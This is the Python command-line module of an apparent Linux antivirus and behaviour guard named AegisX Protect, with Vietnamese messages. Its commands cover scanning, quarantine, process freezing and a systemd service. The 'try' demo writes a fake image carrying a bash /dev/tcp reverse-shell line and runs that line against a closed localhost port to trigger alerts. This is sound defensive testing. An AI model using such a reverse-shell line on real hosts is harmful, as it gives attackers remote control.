"""AegisX Protect — the product-facing commands.

Everyday use is just two commands (or the "AegisX — Bật/Tắt bảo vệ" menu entry):

    aegisx on                      turn protection on (starts now and at every login)
    aegisx off                     turn it off

Everything else is optional:

    aegisx try                     safe trial: fake threats, real alerts — click the buttons
    aegisx protect                 run the guard in the foreground (Ctrl+C to stop)
    aegisx protect-status          is it running? what has it done?
    aegisx protect-config          show / write the config file
    aegisx scan-procs              one-off scan of all running software
    aegisx scan-downloads [DIR…]   one-off scan of the download folders
    aegisx alerts                  recent alerts and actions
    aegisx quarantine list|restore|delete|scan
    aegisx frozen                  processes AegisX has frozen
    aegisx thaw PID [--kill]       release (or end) a frozen process
    aegisx trust FILE|SHA256       never flag this file again
"""

from __future__ import annotations

import argparse
import contextlib
import json
import os
import signal
import subprocess
import sys
from collections.abc import Callable, Iterator, Sequence
from datetime import UTC, datetime
from pathlib import Path

from aegisx_api.protect.config import (
    MODES,
    ProtectConfig,
    default_config_path,
    load_config,
    render_template,
)

COMMANDS = (
    "on", "off", "toggle", "try",
    "protect", "protect-enable", "protect-disable", "protect-status", "protect-config",
    "scan-procs", "scan-downloads", "alerts", "quarantine", "frozen", "thaw", "trust",
)
DESKTOP_ID = "aegisx-protect.desktop"
UNIT_NAME = "aegisx-protect.service"
_RESET, _BOLD, _DIM = "\033[0m", "\033[1m", "\033[2m"
_SEV = {"informational": "\033[90m", "low": "\033[36m", "medium": "\033[33m",
        "high": "\033[35m", "critical": "\033[1;31m"}


def _color() -> bool:
    return sys.stdout.isatty() and not os.environ.get("NO_COLOR")


def _c(code: str, text: str) -> str:
    return f"{code}{text}{_RESET}" if _color() else text


def _config(arguments: argparse.Namespace) -> ProtectConfig:
    path = Path(arguments.config) if getattr(arguments, "config", None) else None
    config = load_config(path)
    if getattr(arguments, "mode", None):
        config.mode = arguments.mode
    if getattr(arguments, "no_popups", False):
        config.desktop_notifications = False
    return config.validate()


# ---------------- protect (daemon) ----------------
def cmd_protect(arguments: argparse.Namespace) -> int:
    from aegisx_api.protect.daemon import Guardian

    config = _config(arguments)
    if arguments.watch:
        config.watch_dirs = [str(Path(p).resolve()) for p in arguments.watch]
    if arguments.no_temp:
        config.temp_dirs = []
    if arguments.notify_only:
        config.download_action = "notify"
    return Guardian(config).run(max_seconds=arguments.duration)


# ---------------- service ----------------
def _repo_root() -> Path:
    return Path(__file__).resolve().parents[5]


def _python() -> Path:
    return _repo_root() / "apps/api/.venv/bin/python"


def _unit_text() -> str:
    return (
        "[Unit]\n"
        "Description=AegisX Protect — download, process and behavior guard\n"
        "After=graphical-session.target\n"
        "PartOf=graphical-session.target\n\n"
        "[Service]\n"
        "Type=simple\n"
        f"ExecStart={_python()} -I -B -m aegisx_api.protect.cli protect\n"
        # SIGTERM only the daemon: it withdraws its own popups and dialogs, then exits.
        # (The default control-group kill hit notify-send too, leaving dead popups.)
        "KillMode=mixed\n"
        "TimeoutStopSec=15\n"
        "Restart=on-failure\n"
        "RestartSec=5\n"
        "Nice=5\n"
        "IOSchedulingClass=idle\n"
        "Environment=NO_COLOR=1\n\n"
        "[Install]\n"
        "WantedBy=graphical-session.target\n"
    )


def _desktop_text() -> str:
    return (
        "[Desktop Entry]\n"
        "Type=Application\n"
        "Name=AegisX — Bật/Tắt bảo vệ\n"
        "Comment=Bật hoặc tắt AegisX Protect: quét file tải về và chương trình đang chạy\n"
        f'Exec="{_python()}" -I -B -m aegisx_api.protect.cli toggle\n'
        "Icon=security-high\n"
        "Terminal=false\n"
        "Categories=System;Security;\n"
        "Keywords=antivirus;security;malware;aegisx;\n"
    )


def _user_unit_path() -> Path:
    base = Path(os.environ.get("XDG_CONFIG_HOME") or Path.home() / ".config")
    return base / "systemd/user" / UNIT_NAME


def _desktop_path() -> Path:
    base = Path(os.environ.get("XDG_DATA_HOME") or Path.home() / ".local/share")
    return base / "applications" / DESKTOP_ID


def _systemctl(*args: str) -> int:
    return subprocess.run(["systemctl", "--user", *args], check=False).returncode  # noqa: S603,S607


def _toast(title: str, body: str) -> None:
    """One plain notification about on/off (the menu entry has no terminal)."""
    import shutil

    notify = shutil.which("notify-send")
    if notify:
        subprocess.run([notify, "-a", "AegisX Protect", "-i", "security-high", title, body],  # noqa: S603
                       check=False, timeout=5)


def cmd_on(arguments: argparse.Namespace) -> int:
    config_path = default_config_path()
    mode = getattr(arguments, "mode", None)
    if not config_path.exists() or mode:
        config = load_config(config_path if config_path.exists() else None)
        if mode:
            config.mode = mode
        config_path.parent.mkdir(parents=True, exist_ok=True)
        config_path.write_text(render_template(config.validate()), encoding="utf-8")
    unit = _user_unit_path()
    unit.parent.mkdir(parents=True, exist_ok=True)
    unit.write_text(_unit_text(), encoding="utf-8")
    desktop = _desktop_path()
    desktop.parent.mkdir(parents=True, exist_ok=True)
    desktop.write_text(_desktop_text(), encoding="utf-8")
    # restart (not "enable --now"): if it was already running, pick up the new unit/code.
    if (_systemctl("daemon-reload") != 0 or _systemctl("enable", UNIT_NAME) != 0
            or _systemctl("restart", UNIT_NAME) != 0):
        print(f"[lỗi] không bật được {UNIT_NAME} (unit đã ghi ở {unit})", file=sys.stderr)
        _toast("AegisX: không bật được bảo vệ", "Xem: journalctl --user -u " + UNIT_NAME)
        return 1
    print(_c("\033[1;32m", "● AegisX đang bảo vệ máy này") +
          " — tự chạy lại mỗi lần đăng nhập.\n"
          "  File tải về có dấu hiệu lạ sẽ được tạm giữ và hỏi bạn; chương trình có hành vi lạ\n"
          "  sẽ được hỏi (nguy hiểm thật thì tạm dừng trước rồi hỏi).\n"
          "  Tắt: aegisx off   ·   hoặc menu ứng dụng → \"AegisX — Bật/Tắt bảo vệ\"\n"
          "  Muốn xem thử cảnh báo trông thế nào: aegisx try")
    _toast("🛡 AegisX đã BẬT bảo vệ", "Đang theo dõi file tải về và chương trình đang chạy.")
    return 0


def cmd_off(_arguments: argparse.Namespace) -> int:
    from aegisx_api.protect.daemon import FrozenStore

    # disable = no longer started at login. The unit file stays: removing it raced a
    # second click of the menu entry that was turning protection back on.
    _systemctl("disable", "--now", UNIT_NAME)
    paused = FrozenStore().live()
    note = ""
    if paused:
        note = (f"{len(paused)} chương trình vẫn đang tạm dừng — bật lại AegisX để quyết định, "
                f"hoặc: aegisx thaw PID")
    print(_c("\033[1;31m", "○ AegisX đã TẮT bảo vệ.") + " Bật lại: aegisx on" +
          (f"\n  {note}" if note else ""))
    _toast("AegisX đã TẮT bảo vệ", note or "Bật lại bất cứ lúc nào từ menu ứng dụng.")
    return 0


@contextlib.contextmanager
def _switch_lock() -> Iterator[None]:
    """Serialize on/off/toggle: a double-click on the menu entry must run as
    "off, then on", never as two interleaved half-switches."""
    import fcntl

    from aegisx_api.protect.config import state_home

    path = state_home() / "switch.lock"
    path.parent.mkdir(parents=True, exist_ok=True)
    with open(path, "w") as handle:
        fcntl.flock(handle, fcntl.LOCK_EX)
        try:
            yield
        finally:
            fcntl.flock(handle, fcntl.LOCK_UN)


def _settled_state(timeout: float = 15.0) -> str:
    """The service state once systemd is not in the middle of starting/stopping it."""
    import time

    deadline = time.monotonic() + timeout
    state = _service_state()
    while state in ("activating", "deactivating", "reloading") and time.monotonic() < deadline:
        time.sleep(0.2)
        state = _service_state()
    return state


def cmd_toggle(arguments: argparse.Namespace) -> int:
    with _switch_lock():
        return cmd_off(arguments) if _settled_state() == "active" else cmd_on(arguments)


def cmd_try(arguments: argparse.Namespace) -> int:
    """A safe trial: harmless fake threats through the real guard, with real alerts."""
    import shutil
    import tempfile
    import threading
    import time

    sandbox = Path(tempfile.mkdtemp(prefix="aegisx-try-"))
    for name in ("XDG_CONFIG_HOME", "XDG_STATE_HOME", "XDG_DATA_HOME"):
        os.environ[name] = str(sandbox / name.lower())
    downloads = sandbox / "Tải xuống"
    downloads.mkdir()
    from aegisx_api.protect.daemon import Guardian

    config = ProtectConfig(watch_dirs=[str(downloads)], temp_dirs=[], initial_scan_hours=0.0,
                           mode="freeze").validate()
    guardian = Guardian(config)
    guardian.remind_frozen = False
    fixture: list[subprocess.Popen[bytes]] = []
    png = (b"\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR\x00\x00\x00\x01\x00\x00\x00\x01\x08"
           b"\x06\x00\x00\x00\x1f\x15\xc4\x89\x00\x00\x00\x00IEND\xaeB`\x82")

    def stage() -> None:
        time.sleep(4)
        # A "wallpaper" with a reverse-shell line appended — never executed by anyone.
        (downloads / "hinh-nen-dep.png").write_bytes(
            png + b"\nbash -i >& /dev/tcp/127.0.0.1/9 0>&1\n")
        time.sleep(8)
        # A reverse-shell-SHAPED program to a closed local port: it connects nowhere.
        fixture.append(subprocess.Popen(
            ["/bin/bash", "-c", "bash -i >& /dev/tcp/127.0.0.1/9 0>&1 & sleep 600 & wait"],
            stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
            start_new_session=True,
            env={**os.environ, "PATH": "/usr/local/bin:/usr/bin:/bin"},  # not the user's PATH
        ))

    print(_c(_BOLD, "AegisX — chạy thử an toàn") + " (không có gì nguy hiểm thật)\n"
          "  1. Sau vài giây: một \"file tải về\" có dấu hiệu lạ → bị tạm giữ, AegisX hỏi bạn.\n"
          "  2. Sau đó: một chương trình giả dạng reverse shell → bị tạm dừng, AegisX hỏi bạn.\n"
          "  Bấm vào thông báo (hoặc \"Xem chi tiết\") để xem giải thích, rồi thử các nút.\n"
          f"  Tự kết thúc sau {int(arguments.seconds)} giây, hoặc Ctrl+C.\n")
    threading.Thread(target=stage, daemon=True).start()
    try:
        guardian.run(max_seconds=arguments.seconds)
    finally:
        for proc in fixture:
            for sig in (signal.SIGCONT, signal.SIGKILL):
                try:
                    os.killpg(proc.pid, sig)
                except (ProcessLookupError, PermissionError):
                    pass
            proc.wait()
        shutil.rmtree(sandbox, ignore_errors=True)
        print("Đã dọn dẹp: file và chương trình giả đã được xoá.")
    return 0


# ---------------- status / alerts ----------------
def _service_state() -> str:
    try:
        out = subprocess.run(  # noqa: S603
            ["systemctl", "--user", "is-active", UNIT_NAME],  # noqa: S607 - systemd's own CLI
            capture_output=True, text=True, timeout=5, check=False,
        )
        return out.stdout.strip() or "unknown"
    except (OSError, subprocess.SubprocessError):
        return "unknown"


def cmd_status(arguments: argparse.Namespace) -> int:
    from aegisx_api.protect.daemon import FrozenStore, read_events, status_path
    from aegisx_api.protect.quarantine import Quarantine

    try:
        status = json.loads(status_path().read_text(encoding="utf-8"))
    except (OSError, ValueError):
        status = None
    alive = False
    age = None
    if status:
        try:
            os.kill(int(status["pid"]), 0)
            alive = True
        except (OSError, ValueError, KeyError):
            alive = False
        try:
            age = (datetime.now(UTC) - datetime.fromisoformat(status["heartbeat"])).total_seconds()
        except (KeyError, ValueError):
            age = None
    frozen = FrozenStore().live()
    quarantined = Quarantine().entries()
    doc = {
        "running": bool(alive and age is not None and age < 60),
        "service": _service_state(), "status": status,
        "frozen": len(frozen), "quarantined": len(quarantined),
        "recent": read_events(10),
    }
    if arguments.json:
        print(json.dumps(doc, indent=2, ensure_ascii=False))
        return 0 if doc["running"] else 3
    starting = bool(alive and status and status.get("phase") == "starting")
    if doc["running"] and not starting:
        state = _c("\033[1;32m", "● ĐANG BẢO VỆ")
    elif starting or doc["service"] == "activating" or (doc["service"] == "active" and not alive):
        state = _c("\033[1;33m", "◐ ĐANG KHỞI ĐỘNG (quét lần đầu)")
    else:
        state = _c("\033[1;31m", "○ KHÔNG CHẠY")
    print(f"{_c(_BOLD, 'AegisX Protect')}  {state}   (service: {doc['service']})")
    if status:
        counts = status.get("counts", {})
        print(f"  chế độ: {status.get('mode')}   tải xuống: {status.get('download_action')}   "
              f"ngưỡng: {status.get('thresholds')}")
        print(f"  đang theo dõi {status.get('watch_count')} thư mục; popup desktop: "
              f"{'có' if status.get('desktop_popups') else 'không'}")
        print(f"  file đã quét={counts.get('files_scanned', 0)} nguy hiểm="
              f"{counts.get('files_flagged', 0)} cách ly={counts.get('quarantined', 0)} · "
              f"tiến trình đã kiểm tra={counts.get('processes_inspected', 0)} cảnh báo="
              f"{counts.get('processes_flagged', 0)} đóng băng={counts.get('frozen', 0)}")
        print(f"  khởi động lúc {status.get('started_at')}, heartbeat {int(age or 0)}s trước")
        guard = status.get("exec_guard")
        if guard:
            st = guard.get("self_test") or {}
            print(f"  chặn trong kernel (exec guard): {guard.get('mode')} · tự kiểm tra: "
                  f"chương trình thường chạy={st.get('normal_program_runs')}, reverse shell bị "
                  f"chặn={st.get('reverse_shell_refused')} · đã chặn {guard.get('denied_total')}")
        else:
            print("  chặn trong kernel (exec guard): chưa cài — "
                  "sudo bash scripts/install-exec-guard.sh")
        gate = status.get("exec_gate") or {}
        if gate.get("connected"):
            print(f"  giữ lệnh đáng ngờ trước khi chạy: đang bật · đang chờ bạn: "
                  f"{gate.get('waiting', 0)}")
        else:
            print("  giữ lệnh đáng ngờ trước khi chạy: chưa cài — "
                  "sudo bash scripts/install-exec-guard.sh")
    else:
        if doc["service"] in ("active", "activating"):
            print("  dịch vụ vừa bật, đang quét lần đầu — xem lại sau vài giây")
        else:
            print("  chưa từng chạy — bật bằng: aegisx on   (xem thử cảnh báo: aegisx try)")
    print(f"  đang đóng băng: {len(frozen)}   ·   trong khu cách ly: {len(quarantined)}")
    if doc["recent"]:
        print(_c(_BOLD, "  gần đây:"))
        for event in doc["recent"][-5:]:
            print("   " + _event_line(event))
    return 0 if doc["running"] else 3


def _event_line(event: dict[str, object]) -> str:
    ts = str(event.get("ts", ""))[11:19]
    kind = str(event.get("kind"))
    sev = str(event.get("severity", ""))
    color = _SEV.get(sev, "")
    if kind == "process_flagged":
        findings = event.get("findings") or []
        top = findings[0]["rule"] if findings else ""  # type: ignore[index]
        return (f"{ts} {_c(color, f'{sev.upper():<8}')} process pid={event.get('pid')} "
                f"score={event.get('score')} {top} [{event.get('response')}] "
                f"{str(event.get('command', ''))[:70]}")
    if kind == "process_noted":
        noted = ",".join(str(f["rule"]) for f in event.get("findings") or [])  # type: ignore[attr-defined]
        return (f"{ts} {_c(_DIM, 'ghi nhận')} process pid={event.get('pid')} "
                f"score={event.get('score')} {noted[:60]} {str(event.get('command', ''))[:70]}")
    if kind in ("exec_held", "exec_allowed", "exec_refused", "exec_abandoned"):
        verb = {"exec_held": "GIỮ LẠI", "exec_allowed": "CHO CHẠY", "exec_refused": "ĐÃ CHẶN",
                "exec_abandoned": "tự thoát"}[kind]
        who = {"user": "bạn chọn", "nobody_answered": "không ai trả lời",
               "no_popup": "không hiện được popup"}.get(str(event.get("by")), "chưa chạy")
        return (f"{ts} {verb:<8} trước khi chạy ({who}) pid={event.get('pid')} "
                f"score={event.get('score', '')} {str(event.get('command', ''))[:70]}")
    if kind in ("file_flagged", "file_quarantined"):
        rules = ",".join(event.get("rules") or [])  # type: ignore[arg-type]
        verb = "QUARANTINED" if kind == "file_quarantined" else "flagged"
        return (f"{ts} {_c(color, f'{sev.upper():<8}')} file {verb} score={event.get('score')} "
                f"{rules[:60]} {event.get('path')}")
    rest = {k: v for k, v in event.items() if k not in ("ts", "kind")}
    return f"{ts} {kind} {json.dumps(rest, ensure_ascii=False)[:120]}"


def cmd_alerts(arguments: argparse.Namespace) -> int:
    from aegisx_api.protect.daemon import read_events

    events = read_events(arguments.limit * 4 if arguments.all else arguments.limit * 2)
    if not arguments.all:
        events = [e for e in events if str(e.get("kind")) not in ("started", "stopped")]
    events = events[-arguments.limit:]
    if arguments.json:
        print(json.dumps(events, indent=2, ensure_ascii=False))
        return 0
    if not events:
        print("Chưa có cảnh báo nào.")
    for event in events:
        print(_event_line(event))
    return 0


# ---------------- scans ----------------
def cmd_scan_procs(arguments: argparse.Namespace) -> int:
    from aegisx_api.detection.defaults import create_default_engine
    from aegisx_api.protect.procscan import ProcessInspector, list_pids

    inspector = ProcessInspector(create_default_engine(), scan_code=not arguments.no_code)
    verdicts = [v for v in inspector.sweep() if v.score >= arguments.min_score]
    total = len(list_pids())
    if arguments.json:
        print(json.dumps([{
            "pid": v.pid, "ppid": v.ppid, "uid": v.uid, "exe": v.exe, "command": v.command,
            "score": v.score, "severity": v.severity,
            "findings": [{"rule": f.rule_id, "score": f.score, "source": f.source,
                          "detail": f.detail} for f in v.findings],
        } for v in verdicts], indent=2, ensure_ascii=False))
    else:
        print(f"{_c(_BOLD, 'Quét phần mềm đang chạy')}: {total} tiến trình, "
              f"{inspector.code_cache.scanned} file thực thi/script được quét tĩnh")
        if os.geteuid() != 0:
            print(_c(_DIM, "  (không phải root: chỉ đọc được file thực thi của tiến trình thuộc "
                     "bạn; dòng lệnh của mọi tiến trình vẫn được kiểm tra)"))
        if not verdicts:
            print(_c("\033[32m", "  ✓ không phát hiện tiến trình nguy hiểm "
                     f"(điểm ≥ {arguments.min_score})"))
        for v in verdicts:
            color = _SEV.get(v.severity, "")
            print(f"{_c(color, f'● {v.severity.upper()} score={v.score}')}  pid={v.pid} "
                  f"uid={v.uid}  {_c(_BOLD, v.command[:100])}")
            print(_c(_DIM, f"    exe: {v.exe or '?'}"))
            for f in v.findings:
                print(f"    {_c(_SEV.get(f.severity, ''), f.rule_id)} score={f.score} "
                      f"[{f.source}] {_c(_DIM, f.detail[:110])}")
    worst = max((v.score for v in verdicts), default=0)
    return 4 if worst >= 80 else 3 if worst >= 60 else 0


def cmd_scan_downloads(arguments: argparse.Namespace) -> int:
    from aegisx_api.detection.defaults import create_default_engine
    from aegisx_api.operator.scan import render, scan_file
    from aegisx_api.protect.quarantine import Quarantine, TrustList

    config = _config(arguments)
    roots = [str(Path(p).resolve()) for p in arguments.paths] or config.watch_dirs
    engine = create_default_engine()
    trust = TrustList()
    quarantine = Quarantine()
    scanned = flagged = moved = 0
    worst = 0
    for root in roots:
        for dirpath, dirnames, filenames in os.walk(root):
            dirnames[:] = [d for d in dirnames if not d.startswith(".")]
            for name in filenames:
                path = os.path.join(dirpath, name)
                try:
                    if not os.path.isfile(path) or os.path.getsize(path) > config.max_file_bytes:
                        continue
                    report = scan_file(path, engine=engine)
                except OSError:
                    continue
                scanned += 1
                if not report.hits or report.score < config.notify_threshold:
                    continue
                if report.sha256 in trust:
                    continue
                flagged += 1
                worst = max(worst, report.score)
                print(render(report) if _color() else _strip(render(report)))
                if arguments.quarantine and report.score >= config.quarantine_threshold:
                    entry = quarantine.add(path, sha256=report.sha256, score=report.score,
                                           severity=report.severity,
                                           rules=[h.rule_id for h in report.hits])
                    moved += 1
                    print(f"  → đã cách ly: {entry.id}")
    print(f"{_c(_BOLD, 'Quét thư mục tải xuống')}: {scanned} file trong {len(roots)} thư mục, "
          f"{flagged} nguy hiểm" + (f", {moved} đã cách ly" if arguments.quarantine else ""))
    return 4 if worst >= 80 else 3 if worst >= 60 else 0


def _strip(text: str) -> str:
    import re

    return re.sub(r"\033\[[0-9;]*m", "", text)


# ---------------- quarantine / frozen / trust ----------------
def cmd_quarantine(arguments: argparse.Namespace) -> int:
    from aegisx_api.protect.daemon import EventLog
    from aegisx_api.protect.quarantine import Quarantine, TrustList

    q = Quarantine()
    action = arguments.action
    if action == "list":
        entries = q.entries()
        if arguments.json:
            from dataclasses import asdict
            print(json.dumps([asdict(e) for e in entries], indent=2, ensure_ascii=False))
            return 0
        if not entries:
            print("Khu cách ly trống.")
        for e in entries:
            print(f"{_c(_BOLD, e.id)}  {_c(_SEV.get(e.severity, ''), e.severity.upper())} "
                  f"score={e.score}  {e.original_path}")
            print(_c(_DIM, f"    {', '.join(e.rules)} · {e.size} bytes · sha256={e.sha256[:16]}… "
                     f"· {e.quarantined_at[:19]}"))
        return 0
    if not arguments.id:
        print("cần ID (xem: aegisx quarantine list)", file=sys.stderr)
        return 2
    try:
        if action == "restore":
            entry = q.get(arguments.id)
            TrustList().add(entry.sha256, entry.original_path)
            dest = q.restore(arguments.id, to=arguments.to)
            EventLog().write("file_restored", id=entry.id, path=str(dest), sha256=entry.sha256)
            print(f"[ok] đã khôi phục {dest} (hash được tin cậy, sẽ không bị cách ly lại)")
        elif action == "delete":
            entry = q.get(arguments.id)
            if not arguments.yes:
                answer = input(f"Xoá vĩnh viễn {entry.original_path}? Không thể hoàn tác [y/N] ")
                if answer.strip().lower() not in ("y", "yes", "c", "co", "có"):
                    print("huỷ.")
                    return 1
            q.delete(arguments.id)
            EventLog().write("file_deleted", id=entry.id, path=entry.original_path)
            print(f"[ok] đã xoá vĩnh viễn {entry.original_path}")
    except KeyError:
        print(f"không có mục cách ly {arguments.id}", file=sys.stderr)
        return 1
    except (OSError, ValueError) as error:
        print(f"[failed] {error}", file=sys.stderr)
        return 1
    return 0


def cmd_frozen(arguments: argparse.Namespace) -> int:
    from aegisx_api.protect.daemon import FrozenStore

    live = FrozenStore().live()
    if arguments.json:
        print(json.dumps({str(k): v for k, v in live.items()}, indent=2, ensure_ascii=False))
        return 0
    if not live:
        print("Không có tiến trình nào đang bị AegisX đóng băng.")
    for pid, entry in sorted(live.items()):
        print(f"{_c(_BOLD, f'pid {pid}')}  score={entry.get('score')}  "
              f"{','.join(entry.get('rules') or [])}  (từ {str(entry.get('frozen_at'))[:19]})")  # type: ignore[arg-type]
        print(_c(_DIM, f"    {entry.get('command')}"))
        print(_c(_DIM, f"    thả: aegisx thaw {pid}   ·   kết thúc: aegisx thaw {pid} --kill"))
    return 0


def cmd_thaw(arguments: argparse.Namespace) -> int:
    from aegisx_api.protect.daemon import thaw_process

    result = thaw_process(arguments.pid, kill=arguments.kill)
    messages = {
        "released": f"[ok] đã thả pid {arguments.pid} (SIGCONT) — tiến trình chạy tiếp",
        "killed": f"[ok] đã kết thúc pid {arguments.pid}",
        "gone": f"pid {arguments.pid} không còn tồn tại",
        "not-frozen-by-aegisx": f"pid {arguments.pid} không do AegisX đóng băng — không động vào",
        "permission-denied": f"không đủ quyền với pid {arguments.pid}",
    }
    print(messages.get(result, result))
    return 0 if result in ("released", "killed") else 1


def cmd_trust(arguments: argparse.Namespace) -> int:
    from aegisx_api.protect.quarantine import TrustList, sha256_file

    target = arguments.target
    if len(target) == 64 and all(c in "0123456789abcdefABCDEF" for c in target):
        digest, note = target.lower(), ""
    else:
        digest, note = sha256_file(target), str(Path(target).resolve())
    TrustList().add(digest, note)
    print(f"[ok] tin cậy {digest} {note}")
    return 0


def cmd_config(arguments: argparse.Namespace) -> int:
    path = Path(arguments.config) if arguments.config else default_config_path()
    if arguments.write:
        if path.exists() and not arguments.force:
            print(f"{path} đã tồn tại (thêm --force để ghi đè)", file=sys.stderr)
            return 1
        config = load_config(path if path.exists() else None)
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(render_template(config), encoding="utf-8")
        print(f"[ok] đã ghi {path}")
        return 0
    config = load_config(path)
    print(f"# {path} ({'có' if path.exists() else 'chưa có — đang dùng mặc định'})")
    print(render_template(config))
    return 0


def _locked(command: Callable[[argparse.Namespace], int]) -> Callable[[argparse.Namespace], int]:
    def run(arguments: argparse.Namespace) -> int:
        with _switch_lock():
            return command(arguments)
    return run


# ---------------- parser ----------------
def build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(prog="aegisx", description=__doc__,
                                     formatter_class=argparse.RawDescriptionHelpFormatter)
    parser.add_argument("--env-file", help=argparse.SUPPRESS)
    sub = parser.add_subparsers(dest="command", required=True)

    p = sub.add_parser("protect", help="run the guard in the foreground")
    p.add_argument("--config")
    p.add_argument("--mode", choices=MODES, help="override the config mode")
    p.add_argument("--watch", nargs="+", metavar="DIR", help="watch these folders instead")
    p.add_argument("--no-temp", action="store_true", help="do not watch /tmp, /var/tmp, /dev/shm")
    p.add_argument("--notify-only", action="store_true", help="alert on files, never quarantine")
    p.add_argument("--no-popups", action="store_true", help="log only, no desktop popups")
    p.add_argument("--duration", type=float, help=argparse.SUPPRESS)  # tests / demos
    p.set_defaults(func=cmd_protect)

    for name in ("on", "protect-enable"):
        p = sub.add_parser(name, help="turn protection on (now and at every login)")
        p.add_argument("--mode", choices=MODES, help=argparse.SUPPRESS)
        p.set_defaults(func=_locked(cmd_on))
    for name in ("off", "protect-disable"):
        sub.add_parser(name, help="turn protection off").set_defaults(func=_locked(cmd_off))
    sub.add_parser("toggle", help="on if off, off if on (the menu entry)").set_defaults(
        func=cmd_toggle)
    p = sub.add_parser("try", help="safe trial with fake threats and real alerts")
    p.add_argument("--seconds", type=float, default=180.0)
    p.set_defaults(func=cmd_try)

    p = sub.add_parser("protect-status")
    p.add_argument("--json", action="store_true")
    p.set_defaults(func=cmd_status)

    p = sub.add_parser("protect-config")
    p.add_argument("--config")
    p.add_argument("--write", action="store_true", help="write the config template")
    p.add_argument("--force", action="store_true")
    p.set_defaults(func=cmd_config)

    p = sub.add_parser("scan-procs", help="scan all running software once")
    p.add_argument("--json", action="store_true")
    p.add_argument("--min-score", type=int, default=60)
    p.add_argument("--no-code", action="store_true", help="skip static scan of executables")
    p.set_defaults(func=cmd_scan_procs)

    p = sub.add_parser("scan-downloads", help="scan download folders once")
    p.add_argument("paths", nargs="*")
    p.add_argument("--config")
    p.add_argument("--quarantine", action="store_true", help="quarantine dangerous files")
    p.set_defaults(func=cmd_scan_downloads)

    p = sub.add_parser("alerts")
    p.add_argument("--limit", type=int, default=20)
    p.add_argument("--all", action="store_true", help="include start/stop records")
    p.add_argument("--json", action="store_true")
    p.set_defaults(func=cmd_alerts)

    p = sub.add_parser("quarantine")
    p.add_argument("action", choices=("list", "restore", "delete"), nargs="?", default="list")
    p.add_argument("id", nargs="?")
    p.add_argument("--to", help="restore to this path instead")
    p.add_argument("--yes", action="store_true", help="delete without asking")
    p.add_argument("--json", action="store_true")
    p.set_defaults(func=cmd_quarantine)

    p = sub.add_parser("frozen")
    p.add_argument("--json", action="store_true")
    p.set_defaults(func=cmd_frozen)

    p = sub.add_parser("thaw")
    p.add_argument("pid", type=int)
    p.add_argument("--kill", action="store_true", help="end the process instead of releasing")
    p.set_defaults(func=cmd_thaw)

    p = sub.add_parser("trust")
    p.add_argument("target", help="file path or sha256")
    p.set_defaults(func=cmd_trust)
    return parser


def main(argv: Sequence[str] | None = None) -> int:
    arguments = build_parser().parse_args(argv)
    try:
        return int(arguments.func(arguments))
    except KeyboardInterrupt:
        return 130


if __name__ == "__main__":
    raise SystemExit(main())
